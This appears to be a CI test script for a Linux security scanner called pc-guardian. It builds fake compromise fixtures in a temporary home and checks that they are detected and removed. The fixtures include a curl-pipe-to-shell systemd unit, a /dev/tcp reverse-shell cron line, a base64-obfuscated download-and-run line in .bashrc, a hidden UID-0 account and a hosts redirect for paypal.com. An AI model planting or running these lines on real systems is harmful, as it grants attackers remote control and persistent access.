#!/usr/bin/env bash
# Self-contained Linux test for pc-guardian (CI: ubuntu-latest GitHub runner).
# Builds fixtures in a temporary HOME and a fake PCG_SYSROOT, runs scan.sh / remediate.sh / deep-scan.sh,
# and prints PASS/FAIL lines. Exits non-zero on any failure. Needs node or python3 (JSON checks only).
# Nothing in the fixtures is ever executed, except a copy of /bin/sleep started from /tmp on purpose.
#   bash tests/unix/linux.sh

ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
LNX="$ROOT/skills/pc-guardian/scripts/linux"
REAL_HOME="$HOME"
REAL_XDG_CONFIG_HOME="${XDG_CONFIG_HOME-__unset__}"
fails=0
passes=0
pass() { echo "PASS: $1"; passes=$((passes + 1)); }
fail() { echo "FAIL: $1"; fails=$((fails + 1)); }
info() { echo "INFO: $1"; }
not() { ! "$@"; }
check() { # check <name> <command...>
    local n="$1"
    shift
    if "$@"; then pass "$n"; else fail "$n"; fi
}

# ------------------------------------------------------------------ JSON helpers (node, else python3)
if command -v node >/dev/null 2>&1; then JS=node
elif command -v python3 >/dev/null 2>&1; then JS=python
else echo "FAIL: node or python3 is required for the JSON checks"; exit 1; fi

# jsfield <file> <dotted.path>: print a scalar (or JSON for objects)
jsfield() {
    if [ "$JS" = node ]; then
        node -e '
            let r; try { r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8")); } catch (e) { console.log("__INVALID_JSON__"); process.exit(0); }
            let v = r; for (const k of process.argv[2].split(".")) v = (v == null ? undefined : v[k]);
            console.log(typeof v === "object" ? JSON.stringify(v) : String(v));' "$1" "$2"
    else
        python3 -c '
import json, sys
try: v = json.load(open(sys.argv[1]))
except Exception: print("__INVALID_JSON__"); sys.exit(0)
for k in sys.argv[2].split("."):
    v = v.get(k) if isinstance(v, dict) else None
print(json.dumps(v, separators=(",", ":")) if isinstance(v, (dict, list)) else ("true" if v is True else "false" if v is False else v))' "$1" "$2"
    fi
}
valid_json() { [ "$(jsfield "$1" meta 2>/dev/null)" != "__INVALID_JSON__" ] && [ -s "$1" ]; }
# has_finding <report> <severity regex> <category> <substring of the finding JSON>
has_finding() {
    if [ "$JS" = node ]; then
        node -e '
            const r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
            const [sev, cat, needle] = process.argv.slice(2);
            process.exit(r.findings.some(f => new RegExp("^(" + sev + ")$").test(f.severity) && f.category === cat && JSON.stringify(f).includes(needle)) ? 0 : 1);' "$@" 2>/dev/null
    else
        python3 -c '
import json, re, sys
r = json.load(open(sys.argv[1])); sev, cat, needle = sys.argv[2:5]
sys.exit(0 if any(re.fullmatch(sev, f["severity"]) and f["category"] == cat and needle in json.dumps(f, ensure_ascii=False, separators=(",", ":")) for f in r["findings"]) else 1)' "$@" 2>/dev/null
    fi
}
has_text() { grep -qF -- "$2" "$1"; }
show_findings() {
    if [ "$JS" = node ]; then
        node -e '
            const r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
            console.log("   summary: " + JSON.stringify(r.summary) + "  duration: " + r.meta.duration_sec + "s");
            for (const f of r.findings) console.log("   " + f.id + " [" + f.severity + "/" + f.category + "] " + f.title);
            if (r.skipped.length) console.log("   skipped: " + r.skipped.join(" | "));' "$1" 2>/dev/null
    else
        python3 -c '
import json, sys
r = json.load(open(sys.argv[1])); print("   summary:", r["summary"], " duration:", r["meta"]["duration_sec"])
for f in r["findings"]: print("   %s [%s/%s] %s" % (f["id"], f["severity"], f["category"], f["title"]))
if r["skipped"]: print("   skipped: " + " | ".join(r["skipped"]))' "$1" 2>/dev/null
    fi
}
status_of() { jsfield "$1" status; }
id_of() { jsfield "$1" data.id; }

echo "== environment"
echo "bash: $BASH_VERSION  kernel: $(uname -r)  user: $(id -un) (uid $(id -u))  json: $JS"
[ -r /etc/os-release ] && (. /etc/os-release && echo "os: $PRETTY_NAME")
for s in scan.sh remediate.sh deep-scan.sh; do check "syntax $s (bash -n)" bash -n "$LNX/$s"; done

# ------------------------------------------------------------------ fixtures
TMP="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/pcgtest.XXXXXX")" && pwd -P)"
BIN=""
BDIR=""
SPID=""
cleanup() {
    [ -n "$SPID" ] && kill "$SPID" 2>/dev/null
    [ -n "$BDIR" ] && rm -rf "$BDIR"
    chmod -R u+rwX "$TMP" 2>/dev/null
    rm -rf "$TMP"
}
trap cleanup EXIT
export HOME="$TMP/home"
export XDG_CONFIG_HOME="$HOME/.config"
export XDG_STATE_HOME="$TMP/state"
export PCG_SYSROOT="$TMP/sys"
SR="$PCG_SYSROOT"
mkdir -p "$HOME/.config/systemd/user" "$HOME/.config/autostart" "$HOME/Downloads" "$HOME/Desktop" \
    "$SR/etc/cron.d" "$SR/etc/xdg/autostart" "$SR/etc/systemd/system"

cat >"$HOME/.config/systemd/user/updater.service" <<'EOF'
[Unit]
Description=Totally normal updater

[Service]
ExecStart=/bin/sh -c "curl -fsSL http://example.invalid/x | sh"

[Install]
WantedBy=default.target
EOF
mkdir -p "$HOME/.config/systemd/user/default.target.wants"
ln -s ../updater.service "$HOME/.config/systemd/user/default.target.wants/updater.service"
CRON_LINE='*/5 * * * * root bash -c "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"'
printf '# m h dom mon dow user command\nSHELL=/bin/sh\n%s\n' "$CRON_LINE" >"$SR/etc/cron.d/sysupdate"
printf '[Desktop Entry]\nType=Application\nName=Updater\nExec=/tmp/.cache-x/update --silent\n' >"$HOME/.config/autostart/x.desktop"
printf '[Desktop Entry]\nType=Application\nName=Tray\nExec=/usr/bin/pcg-tray-test\n' >"$SR/etc/xdg/autostart/pcg-tray.desktop"
RC_LINE='echo Y3VybCBodHRwOi8vZXhhbXBsZS5pbnZhbGlkL3ggfCBzaA== | base64 -d | bash'
printf '# ~/.bashrc\nalias ll="ls -alF"\nexport PATH="$HOME/bin:$PATH"\n%s\n' "$RC_LINE" >"$HOME/.bashrc"
cp "$HOME/.bashrc" "$TMP/bashrc.orig"
echo "/usr/local/lib/libpcgtest.so" >"$SR/etc/ld.so.preload"
printf 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nsupport:x:0:0::/var/lib/support:/bin/bash\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\n' >"$SR/etc/passwd"
printf '#!/bin/sh\necho "not really an invoice"\n' >"$HOME/Downloads/invoice.pdf.sh"
chmod +x "$HOME/Downloads/invoice.pdf.sh"
printf '127.0.0.1 localhost\n::1 localhost ip6-localhost ip6-loopback\n0.0.0.0 ads.example.com\n203.0.113.66 www.paypal.com paypal.com\n' >"$SR/etc/hosts"
INV_SHA="$(sha256sum "$HOME/Downloads/invoice.pdf.sh" | awk '{ print $1 }')"

# ------------------------------------------------------------------ scan with fixtures
echo "== scan.sh with fixtures"
R1="$TMP/r1.json"
bash "$LNX/scan.sh" --checks persistence,accounts,network,files --out "$R1" >"$TMP/r1.log" 2>&1
check "scan exit code 0" [ $? -eq 0 ]
check "scan JSON is valid" valid_json "$R1"
show_findings "$R1"
check "meta.platform == linux" [ "$(jsfield "$R1" meta.platform)" = linux ]
check "user systemd unit with curl|sh is high" has_finding "$R1" high persistence "updater.service"
check "user unit evidence says enabled" has_finding "$R1" high persistence '"enabled":true'
check "cron.d /dev/tcp reverse shell is high" has_finding "$R1" high persistence "/dev/tcp/203.0.113.7"
check "autostart Exec in /tmp is flagged" has_finding "$R1" "high|medium" persistence "x.desktop"
check "system autostart with a missing program is not high" not has_finding "$R1" high persistence "pcg-tray.desktop"
check "~/.bashrc base64 pipe is flagged" has_finding "$R1" "high|medium" persistence "base64 -d"
check "ld.so.preload entry is high" has_finding "$R1" high persistence "ld.so.preload"
check "second UID 0 account is high" has_finding "$R1" high accounts '"user":"support"'
check "invoice.pdf.sh double extension is flagged" has_finding "$R1" "high|medium" files "invoice.pdf.sh"
check "hosts redirect of paypal.com is high" has_finding "$R1" high network "paypal.com"
check "hosts blocklist entry alone is not called suspicious" not has_finding "$R1" high network '"suspicious":["0.0.0.0'
check "inventory has autostarts" has_text "$R1" '"autostarts":['
check "fix for the cron line names remove-cron-line" has_finding "$R1" high persistence "remove-cron-line"

echo "== scan.sh --path only"
R2="$TMP/r2.json"
bash "$LNX/scan.sh" --path "$HOME/Downloads" --out "$R2" >/dev/null 2>&1
check "--path JSON is valid" valid_json "$R2"
check "--path alone runs no other checks" [ "$(jsfield "$R2" meta.checks)" = "[]" ]
check "--path finds the double extension" has_finding "$R2" "high|medium" files "invoice.pdf.sh"
check "--path inventories the script with sha256" has_text "$R2" "$(printf '%s' "$INV_SHA" | tr 'a-f' 'A-F')"
bash "$LNX/scan.sh" --checks nope >/dev/null 2>&1
check "unknown check is rejected (exit 2)" [ $? -eq 2 ]

# ------------------------------------------------------------------ processes
echo "== processes: program from a temp folder, then deleted while running"
# Some coreutils builds (e.g. uutils on newer Ubuntu images) are multi-call binaries that pick the
# command from the executable's file name, so the copy must be named exactly "sleep" (in a unique folder).
# Some machines mount /tmp noexec, so try each temp folder.
SPID=""
for d in /tmp /var/tmp /dev/shm; do
    BDIR="$d/pcg-test-$$"
    BIN="$BDIR/sleep"
    { mkdir -p "$BDIR" && cp /bin/sleep "$BIN" && chmod +x "$BIN"; } 2>/dev/null || continue
    (exec -a sleep "$BIN" 300) 2>"$TMP/sleep.err" &
    SPID=$!
    sleep 1
    EXE="$(readlink "/proc/$SPID/exe" 2>&1)"
    echo "   tried $d: PID $SPID, /proc exe -> ${EXE:-<none>}"
    [ -n "$EXE" ] && [ "$EXE" = "$(readlink -f "$BIN")" ] && break
    # diagnostics for CI logs
    if kill -0 "$SPID" 2>/dev/null; then echo "   (process alive: $(tr '\0' ' ' <"/proc/$SPID/cmdline" 2>&1); stat: $(awk '{print $3}' "/proc/$SPID/stat" 2>&1))"
    else wait "$SPID"; echo "   (process exited with $?; stderr: $(head -c 300 "$TMP/sleep.err"); file: $(ls -l "$BIN" 2>&1); mount: $(findmnt -no OPTIONS -T "$d" 2>&1))"; fi
    kill "$SPID" 2>/dev/null; rm -rf "$BDIR"; SPID=""
done
if [ -n "$SPID" ]; then
    R3="$TMP/r3.json"
    bash "$LNX/scan.sh" --checks processes --out "$R3" >/dev/null 2>&1
    check "processes JSON is valid" valid_json "$R3"
    check "program running from a temp folder is high" has_finding "$R3" high processes "pcg-test-$$/sleep"
    [ -n "$BDIR" ] && rm -rf "$BDIR"
    R4="$TMP/r4.json"
    bash "$LNX/scan.sh" --checks processes --out "$R4" >/dev/null 2>&1
    check "deleted program file of a running process is high" has_finding "$R4" high processes "pcg-test-$$/sleep (deleted)"
    show_findings "$R4"
else
    fail "could not run a copied program from /tmp, /var/tmp or /dev/shm on this machine"
fi

# ------------------------------------------------------------------ remediate
echo "== remediate.sh"
RM="$LNX/remediate.sh"
STATE="$XDG_STATE_HOME/pc-guardian"
J="$TMP/a.json"
rem() { bash "$RM" "$@" >"$J" 2>"$TMP/a.err"; }

rem --action quarantine --path "$HOME/Downloads/invoice.pdf.sh"
check "quarantine dry-run status" [ "$(status_of "$J")" = dry-run ]
check "dry-run left the file in place" [ -f "$HOME/Downloads/invoice.pdf.sh" ]
check "dry-run wrote no backup record" [ -z "$(ls -A "$STATE/backups" 2>/dev/null)" ]

rem --action quarantine --path "$HOME/Downloads/invoice.pdf.sh" --confirmed
check "quarantine done" [ "$(status_of "$J")" = "done" ]
QID="$(id_of "$J")"
check "file moved away" [ ! -e "$HOME/Downloads/invoice.pdf.sh" ]
check "quarantined copy has no permissions" [ "$(stat -c %a "$STATE/quarantine/$QID/invoice.pdf.sh.quarantine" 2>/dev/null)" = 0 ]
rem --action list
check "list shows the quarantine" has_text "$J" "$QID"
rem --action undo --id "$QID" --confirmed
check "undo quarantine done" [ "$(status_of "$J")" = "done" ]
check "file restored with same content" [ "$(sha256sum "$HOME/Downloads/invoice.pdf.sh" 2>/dev/null | awk '{ print $1 }')" = "$INV_SHA" ]
check "file restored executable" [ -x "$HOME/Downloads/invoice.pdf.sh" ]
check "backup marked undone" [ -f "$STATE/backups/$QID.undone" ]

rem --action remove-profile-line --file "$HOME/.bashrc" --line "$RC_LINE"
check "remove-profile-line dry-run changes nothing" cmp -s "$HOME/.bashrc" "$TMP/bashrc.orig"
rem --action remove-profile-line --file "$HOME/.bashrc" --line "$RC_LINE" --confirmed
check "remove-profile-line done" [ "$(status_of "$J")" = "done" ]
PID1="$(id_of "$J")"
check "line removed" not grep -qF -- "$RC_LINE" "$HOME/.bashrc"
check "other lines kept" grep -qF 'alias ll="ls -alF"' "$HOME/.bashrc"
rem --action undo --id "$PID1" --confirmed
check "undo restores .bashrc exactly" cmp -s "$HOME/.bashrc" "$TMP/bashrc.orig"
rem --action remove-profile-line --file "$HOME/.bashrc" --line "no such line"
check "missing line is an error" [ "$(status_of "$J")" = error ]
printf '%s\n' "$RC_LINE" >"$TMP/link-target"
ln -s "$TMP/link-target" "$HOME/.profile-link"
rem --action remove-profile-line --file "$HOME/.profile-link" --line "$RC_LINE" --confirmed
check "remove-profile-line refuses a symlink" [ "$(status_of "$J")" = error ]
check "symlink target left alone" grep -qxF -- "$RC_LINE" "$TMP/link-target"
rm -f "$HOME/.profile-link"
check "no stray pcg-rm temp files" bash -c '! ls "${TMPDIR:-/tmp}"/pcg-rm.* >/dev/null 2>&1'

cp "$SR/etc/cron.d/sysupdate" "$TMP/cron.orig"
rem --action remove-cron-line --file "$SR/etc/cron.d/sysupdate" --line "$CRON_LINE" --confirmed
check "remove-cron-line (file) done" [ "$(status_of "$J")" = "done" ]
CID="$(id_of "$J")"
check "cron line removed, comment kept" bash -c '! grep -qF -- "$1" "$2" && grep -q "^SHELL=" "$2"' _ "$CRON_LINE" "$SR/etc/cron.d/sysupdate"
rem --action undo --id "$CID" --confirmed
check "undo restores the cron file" cmp -s "$SR/etc/cron.d/sysupdate" "$TMP/cron.orig"

WANT="$HOME/.config/systemd/user/default.target.wants/updater.service"
PCG_NO_SYSTEMCTL=1 rem --action disable-unit --unit updater.service --user-unit
check "disable-unit dry-run" [ "$(status_of "$J")" = dry-run ]
check "disable-unit dry-run keeps the enable link" [ -L "$WANT" ]
PCG_NO_SYSTEMCTL=1 rem --action disable-unit --unit updater.service --user-unit --confirmed
check "disable-unit (no systemctl) done" [ "$(status_of "$J")" = "done" ]
UID1="$(id_of "$J")"
check "enable link removed" not test -L "$WANT"
PCG_NO_SYSTEMCTL=1 rem --action undo --id "$UID1" --confirmed
check "undo recreates the enable link" [ "$(readlink "$WANT" 2>/dev/null)" = ../updater.service ]
if command -v systemctl >/dev/null 2>&1 && systemctl --user show-environment >/dev/null 2>&1; then
    info "systemctl --user works here; the systemctl path is exercised only on real sessions (the fixture unit lives in a fake HOME)."
else
    info "systemctl --user is not reachable on this runner; tested the link-removal fallback only."
fi
rem --action disable-unit --unit 'bad/name' --user-unit
check "invalid unit name rejected" [ "$(status_of "$J")" = error ]

rem --action disable-autostart --file "$HOME/.config/autostart/x.desktop" --confirmed
check "disable-autostart (user entry) done" [ "$(status_of "$J")" = "done" ]
AID="$(id_of "$J")"
check "user autostart moved away" [ ! -e "$HOME/.config/autostart/x.desktop" ]
R5="$TMP/r5.json"
bash "$LNX/scan.sh" --checks persistence --out "$R5" >/dev/null 2>&1
check "re-scan no longer reports x.desktop" not has_finding "$R5" "high|medium" persistence "x.desktop"
rem --action undo --id "$AID" --confirmed
check "undo restores the autostart" [ -f "$HOME/.config/autostart/x.desktop" ]
rem --action disable-autostart --file "$SR/etc/xdg/autostart/pcg-tray.desktop" --confirmed
check "disable-autostart (system entry) done" [ "$(status_of "$J")" = "done" ]
OID="$(id_of "$J")"
check "override with Hidden=true created" grep -qx 'Hidden=true' "$HOME/.config/autostart/pcg-tray.desktop"
check "system file untouched" grep -q 'pcg-tray-test' "$SR/etc/xdg/autostart/pcg-tray.desktop"
rem --action undo --id "$OID" --confirmed
check "undo removes the override" [ ! -e "$HOME/.config/autostart/pcg-tray.desktop" ]

rem --action quarantine --path /etc
check "refuses to quarantine /etc" [ "$(status_of "$J")" = error ]
rem --action undo --id 20990101-000000-zzzz --confirmed
check "undo with a bad id is an error" [ "$(status_of "$J")" = error ]

sleep 300 &
KP=$!
rem --action stop-process --pid "$KP"
check "stop-process dry-run leaves it running" kill -0 "$KP"
rem --action stop-process --pid "$KP" --confirmed
check "stop-process done" [ "$(status_of "$J")" = "done" ]
wait "$KP" 2>/dev/null
check "process is gone" not kill -0 "$KP" 2>/dev/null
check "actions.log has entries" [ -s "$STATE/actions.log" ]

# ------------------------------------------------------------------ deep-scan (no installs, no downloads)
echo "== deep-scan.sh"
DS="$LNX/deep-scan.sh"
bash "$DS" --tool yara --path "$HOME/Downloads" >"$J" 2>/dev/null
check "deep-scan yara returns JSON (status $(status_of "$J"))" bash -c 'case "$1" in missing|dry-run|done|error) exit 0 ;; *) exit 1 ;; esac' _ "$(status_of "$J")"
check "deep-scan yara never pretends success without yara" bash -c 'command -v yara >/dev/null || [ "$1" = missing ]' _ "$(status_of "$J")"
bash "$DS" --tool install --package yara >"$J" 2>/dev/null
check "deep-scan install without --confirmed changes nothing (status $(status_of "$J"))" bash -c 'case "$1" in missing|dry-run|ok) exit 0 ;; *) exit 1 ;; esac' _ "$(status_of "$J")"
bash "$DS" --tool outdated >"$J" 2>/dev/null
check "deep-scan outdated returns JSON (status $(status_of "$J"))" bash -c 'case "$1" in done|error) exit 0 ;; *) exit 1 ;; esac' _ "$(status_of "$J")"
info "outdated: $(jsfield "$J" message)"

# ------------------------------------------------------------------ full default scan of the real machine
echo "== full default scan (real HOME, no fixtures)"
kill "$SPID" 2>/dev/null
SPID=""
export HOME="$REAL_HOME"
if [ "$REAL_XDG_CONFIG_HOME" = __unset__ ]; then unset XDG_CONFIG_HOME; else export XDG_CONFIG_HOME="$REAL_XDG_CONFIG_HOME"; fi
unset PCG_SYSROOT
RF="$TMP/full.json"
start=$(date +%s)
bash "$LNX/scan.sh" --out "$RF" --html "$TMP/full.html" >"$TMP/full.log" 2>&1
rc=$?
check "full scan exit code 0" [ $rc -eq 0 ]
check "full scan JSON is valid" valid_json "$RF"
check "full scan meta.platform == linux" [ "$(jsfield "$RF" meta.platform)" = linux ]
check "full scan ran all checks" [ "$(jsfield "$RF" meta.checks)" = '["processes","persistence","accounts","network","files","browser","hardening"]' ]
check "full scan finished in under 3 minutes" [ $(($(date +%s) - start)) -lt 180 ]
if [ -f "$ROOT/skills/pc-guardian/scripts/common/report-template.html" ]; then check "HTML report written" [ -s "$TMP/full.html" ]; fi
show_findings "$RF"
nhigh="$(jsfield "$RF" summary.high)"
if [ "$nhigh" != 0 ]; then
    echo "WARN: the full scan of this (presumably clean) machine has $nhigh high finding(s); likely false positives to calibrate:"
    grep -o '"severity":"high"[^}]*"title":"[^"]*"' "$RF" | sed 's/.*"title":"/   - /; s/"$//'
fi

echo
echo "== $passes passed, $fails failed"
[ "$fails" -eq 0 ]
